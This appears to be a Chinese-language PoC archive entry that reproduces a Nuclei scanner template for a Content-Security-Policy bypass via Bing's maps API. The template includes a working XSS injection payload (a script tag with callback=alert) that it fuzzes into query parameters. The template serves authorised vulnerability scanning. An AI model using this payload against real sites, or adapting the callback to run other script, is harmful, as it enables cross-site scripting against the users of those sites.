---
title: 'bing-csp-bypass: Content-Security-Policy Bypass - Bing'
cve: ''
severity: 中危
type: ''
vendor: ''
product: bing
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/bing-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/K49dZf5EXTmMBLVCuiqdzD_9iA-TE_bZDyuxEHA-kqNV51eXi-KLpmAY1WT9x-hJLfHeDVsW2btqObnn4J4zC0Qau54tyLuxTwY
references:
- https://s4e.io/tools/bing-api-content-security-policy-bypass-scanner
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
---

# bing-csp-bypass: Content-Security-Policy Bypass - Bing

> 数据来源：[BiuPoC](https://poc.biu.life/ti/K49dZf5EXTmMBLVCuiqdzD_9iA-TE_bZDyuxEHA-kqNV51eXi-KLpmAY1WT9x-hJLfHeDVsW2btqObnn4J4zC0Qau54tyLuxTwY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：bing
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: bing-csp-bypass

info:
  name: Content-Security-Policy Bypass - Bing
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,bing,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "bing.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: bing_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.bing.com/api/maps/mapcontrol?key=AlSfV3wSTlPFqxEdS97v1d1ZK25Qg4OxZerOAjFYQPZwtY4bQqhz4jDRou_kCmbJ&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "bing_csp_xss == true"
# digest: 4a0a00473045022007dc8804ee955fc9a3638777598e2d9c23abe07daa1f15094f5be48a136118e6022100e2d84e009f7c2ed793e592ad391262ef0d5b132cea7f3f3b5ee744b0ea1092f7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bing-csp-bypass-content-security-policy-bypass-bing.yaml`](../../pocs/2025/2025_bing-csp-bypass-content-security-policy-bypass-bing.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/bing-csp-bypass.yaml
- https://s4e.io/tools/bing-api-content-security-policy-bypass-scanner
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
